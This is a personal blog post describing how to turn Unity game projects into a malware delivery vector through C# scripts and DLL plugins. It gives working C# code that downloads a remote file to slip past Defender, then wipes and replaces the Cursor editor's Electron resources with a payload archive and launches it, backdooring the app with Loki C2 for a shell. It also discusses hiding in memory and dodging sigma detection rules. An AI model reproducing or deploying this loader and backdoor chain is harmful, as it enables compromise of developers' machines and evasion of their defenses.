---
layout: post
title: "Red Teaming a Game Dev studio because I hate my professor"
permalink: /posts/GameStudioRedTeaming/
date: 2025-05-23 10:00:00 +0000
---

![img_22.png](../assets/images/img_22.png)


- Introduction
- Is this even possible?
- Building the attack path
- Creating and loading a test DLL
  - Integrating DLLs into Unity scripts
- Proof Of Concepts:
  - PoC Zero: Bare Plugin Beacon 
  - PoC One: Reflective DLL Loader
  - PoC Two: Base64 Payload delivery
  - PoC Three: Loki C2 Payload Delivery
- Bypassing defenses
- Process and memory analysis
- Operational security considerations
- Conclusion

### DISCLAIMER

This post is made for eductional & entertainment purposes I dont actually want to hack my professor :))


# Is this even possible?
After doing some research I realised that Unity's scripting language actually is in C#, I had a little funny wunky idea... a little tick pocking in my head.
"Can I execute commands with this?", So I tried the most basic one which was literally spawning cmd.exe and running whoami, I didnt know what I expected but it worked!.

But Wouldnt it be weird that Unity is reaching out to the internet? Well... No, since surprisingly Unity Hub and the Unity Scene both reach out to the internet as can be seen here

![img_6.png](../assets/images/img_6.png)

So I started crafting my elaborate plan slowly but surely while also researching about this topic as much as I can. I thought about using the C# scripting langauge as a loader
and having it run my shellcode but in all honesty it felt pretty boring and stereotypical, I wanted to try something atleast slightly more different or innovative.

And that's when I found out that Unity actually accepts DLL's as plugins. Then truly then the possibilites became endless, ofcourse there are some restrictions like that it needs
it be in the 4.7/8 .NET framework and its very finnicky when it comes to said DLLs as they are usually written in C#, **[it does accept](https://docs.unity3d.com/Manual/plug-ins.html)** DLL's written in any native language. it can be 
Very VERY inconvenient to deal with so for now we will start with a basic C# Payload then with a Native one.

So were going to work with the C# DLLs. The attack path is going to be pretty simple.




# Building an attack path?
Well I will create Multiple PoC's, A simple main one which essentially proved we can do code execution.

The Second will be much harder. It will download our binary and execute it in memory like a regular reflective loader, the difficulty doesnt come from the malware technique but rather with how Unity interacts with these Native DLL's. 

The Third will be the same implementation of two but in Rust.
then it would decode that blob in memory and unzip its contents in the electron app and then get our shell back

I will upload the code for both PoC's on my github, Are they both scuffed? yes. its my first time ever writing anything in C# so please do excuse any stupidity you might see

this is the attack chain and its possibilities are gonna sorta look like this now...

![img_5.png](../assets/images/img_5.png)

# Creating and loading a test DLL

This effectively means we can do DLL sideloading for free, the DLL Plugin can serve as a first stage loader. it is also possible to do sRDI with this

Alright... Lets start cooking!, first lets cook up the DLL which needs to be a class library

```
using UnityEngine; 
namespace RedTeamingDLL
{
    public class Dummy:MonoBehaviour
    {
        public static int Add(int a, int b)
        {
            return a + b;
        }
    }
}
```


then we can save that file and build it, after doing so create a folder in unity called "Plugins" and drop inside of it the DLL that you just created.



Now we will deal with the Unity C# script that is going to call the DLL, C# Scripting is different from the usual C# logic. It doesnt deal with a main or anything of the sort
and abides by `Void Start()` and `void Update()` Functions. The `Void Start()` function runs once when the game is launched while the `Void Update()` runs every frame (a frame is 1/24 of a second)

before doing so we need to add a unity DLL as a projet reference

![alt text](image.png)



In the code below we will be calling the function from the DLL and using it to add numbers together

```
using UnityEngine;
using RedTeamingDLL;

namespace Assets.Scripts
{
    public class TestDLL : MonoBehaviour
    {
        void Start()
        {
        
        }
        void Update()
        {
            int sum = Dummy.Add(2, 3);
            Debug.Log("Sum is: " + sum);
        }
    }
}
```



Here we run the DLL to test if it works and it does!, were able to actually use the functions from the DLL!

![img_14.png](../assets/images/img_14.png)



# Proof Of Concepts: 

## Bare Bones plugin

Due to the nature of Unity, we are unable to slap binary into the C# Script to be run, 


## Using Loki C2

I have modified the script to now call a DLL loader which essentially a basic test for malware dropping and transfer 



![img_7.png](../assets/images/img_7.png)


excuse me what the fuck?, welp no more certutil I guess LOL.

![img_8.png](../assets/images/img_8.png)

![img_10.png](../assets/images/img_10.png)

![img_11.png](../assets/images/img_11.png)

![img_12.png](../assets/images/img_12.png)


To evade this was pretty simple, it was just to use C#'s libraries to do everything that I really wanted


```
using UnityEngine;
using System.Net.Http;
using System.IO;
using System.Threading.Tasks;

public class Transfer : MonoBehaviour
{
    private static readonly HttpClient httpClient = new HttpClient();

    void Update()
    {
        if (Input.GetKeyDown(KeyCode.Space))
        {
            DownloadTextFile();
        }
    }

    private async void DownloadTextFile()
    {
        string url = "https://pastebin.com/raw/juryCH2d";
        string fileName = "test.txt";
        string filePath = Path.Combine(Application.persistentDataPath, fileName);

        byte[] fileBytes = await httpClient.GetByteArrayAsync(url);
        await File.WriteAllBytesAsync(filePath, fileBytes);
        string TextInside = System.Text.Encoding.UTF8.GetString(fileBytes, 0, fileBytes.Length);
        Debug.Log($"File downloaded to: {filePath} + The content inside of it is {TextInside} ");
    }
}
```

and it works! we are able to evade defender!

![img_13.png](../assets/images/img_13.png)



# Proof Of Concepts (POC):

## Bare Plugin

The first POC will have a DLL payload simply attached to the project, but because Unity's DLLs follow a very specific function of `void start()` and `Void Update()`, if the 
plugin doesnt follow this format then interms of malware we are really locked into using the plugin as a loader. But that doesnt really limit us from techniques like sRDI or anything of the sort, simply because we know what the structure required from unity is. So we can create very specific loaders based on that!

Now we can have to create a function in which we backup the original resource files 

```
public static string BackupLocation()
{
    string original = Environment.ExpandEnvironmentVariables(@"%localappdata%\Programs\cursor\resources");
    string destination = Environment.ExpandEnvironmentVariables(@"%localappdata%\Programs\cursor\resourcesBackup");

    if (!Directory.Exists(original))
    {
        return $"Source directory does not exist: {original}";
    }

    try
    {
        BackupLocationFiles(original, destination);
        return $"Copied from {original} to {destination}";
    }
    catch (Exception ex)
    {
        return $"Failed to copy folder: {ex.Message}";
    }
}

private static void BackupLocationFiles(string sourceDir, string destDir)
{
    Directory.CreateDirectory(destDir);

    // Copy files
    foreach (var file in Directory.GetFiles(sourceDir))
    {
        var destFile = Path.Combine(destDir, Path.GetFileName(file));
        File.Copy(file, destFile, true);
    }

    // Copy subdirectories
    foreach (var dir in Directory.GetDirectories(sourceDir))
    {
        var destSubDir = Path.Combine(destDir, Path.GetFileName(dir));
        BackupLocationFiles(dir, destSubDir);
    }
}
```


After backing up we move on by deleting the contents of the original files


```
public static string DeleteContets()
{
    string Resource1 = Environment.ExpandEnvironmentVariables(@"%localappdata%\Programs\cursor\resources");

    if (!Directory.Exists(Resource1))
    {
        return $"Directory does not exist: {Resource1}";
    }

    // Delete files
    foreach (string file in Directory.GetFiles(Resource1, "*", SearchOption.AllDirectories))
    {
        try
        {
            File.SetAttributes(file, FileAttributes.Normal);
            File.Delete(file);
            Console.WriteLine($"Deleted file: {file}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"Failed to delete file {file}: {ex.Message}");
        }
    }

    // Delete directories from deepest to shallowest
    foreach (string dir in Directory.GetDirectories(Resource1, "*", SearchOption.AllDirectories)
                 .OrderByDescending(d => d.Length))
    {
        try
        {
            if (Directory.Exists(dir))
            {
                Directory.Delete(dir, true);
                Console.WriteLine($"Deleted folder: {dir}");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"Failed to delete folder {dir}: {ex.Message}");
        }
    }

    return $"All contents deleted in {Resource1}";
}
```

Now we extract the files from the Zip file thats present on the hard disk to the target directory of our choosing

```
public static string ExtractDiskHardDisk()
{
    string zipFilePath = @"F:\Payloads\app.zip";
    string extractToPath = Environment.ExpandEnvironmentVariables(@"%localappdata%\Programs\cursor\resources\");

    if (!File.Exists(zipFilePath))
    {
        return $"ZIP file does not exist: {zipFilePath}";
    }

    try
    {
        Directory.CreateDirectory(extractToPath);

        using (ZipArchive archive = ZipFile.OpenRead(zipFilePath))
        {
            foreach (ZipArchiveEntry entry in archive.Entries)
            {
                string destinationPath = Path.Combine(extractToPath, entry.FullName);

                // Create directory if needed
                string destinationDir = Path.GetDirectoryName(destinationPath);
                if (!Directory.Exists(destinationDir))
                {
                    Directory.CreateDirectory(destinationDir);
                }

                // Skip directory entries
                if (string.IsNullOrEmpty(entry.Name))
                    continue;

                // Delete existing file if exists
                if (File.Exists(destinationPath))
                {
                    File.SetAttributes(destinationPath, FileAttributes.Normal);
                    File.Delete(destinationPath);
                }

                entry.ExtractToFile(destinationPath);
            }
        }

        return $"app.zip extracted to: {extractToPath}";
    }
    catch (Exception ex)
    {
        return $"Extraction failed: {ex.Message}";
    }

}
```

and simply... we just run the process! :))

```
public static string RunProcess()
    {
        string PathToExe = Environment.ExpandEnvironmentVariables(@"%localappdata%\Programs\cursor\Cursor.exe");
        Process process = Process.Start(PathToExe);
        return $"Cursor Ran with the PID of {process.Id}";
    }
}
```

this allows us to get a Shell on the machine that were on and we can see this when we get the PID back... but wait.

![img_15.png](../assets/images/img_15.png)

Why would the PID's be different?. well thats just inherent because of how Loki C2 works! here is an excerpt explained by the [man himself](https://www.ibm.com/think/x-force/bypassing-windows-defender-application-control-loki-c2);


```
How Electron applications execute Node.js JavaScript
At runtime, an Electron application reads JavaScript files, interprets their code and executes them within the Electron process. 
The animation below demonstrates how the Microsoft Teams Electron application reads a JavaScript file at runtime, which then uses the child_process module to execute whoami.exe.
```

So if we do a simple searching using SysInformer we can see evidence of that here

![img_16.png](../assets/images/img_16.png)

The Loki agent of the PID 9028 has the PPID of 43080 who is the Cursor Process that we just ran!. we can just search this PID too for more confirmation.

![img_17.png](../assets/images/img_17.png)

![img_18.png](../assets/images/img_18.png)

and thats just it!. we were able to also trace back the PID to Unity!

But what about memory? how does the memory look?, well the original cursor without the backdoor looks like this 

![img_19.png](../assets/images/img_19.png)

as we can see there is ALOT of RWX and compared to Loki c2....

![img_20.png](../assets/images/img_20.png)

Wow okay thats really fuck all, so because there isnt alot of RWX anyways it becomes much harder to track loki c2 as cursor itself also is a big fan of having unbacked memory!

well... what about the evasion?, the sigma rules so far are as follows
![img_21.png](../assets/images/img_21.png)

it looks for these following processes and monitors for them, the simplest bypass is to really backdoor an electron app that hasnt been reported vulnerable to loki c2









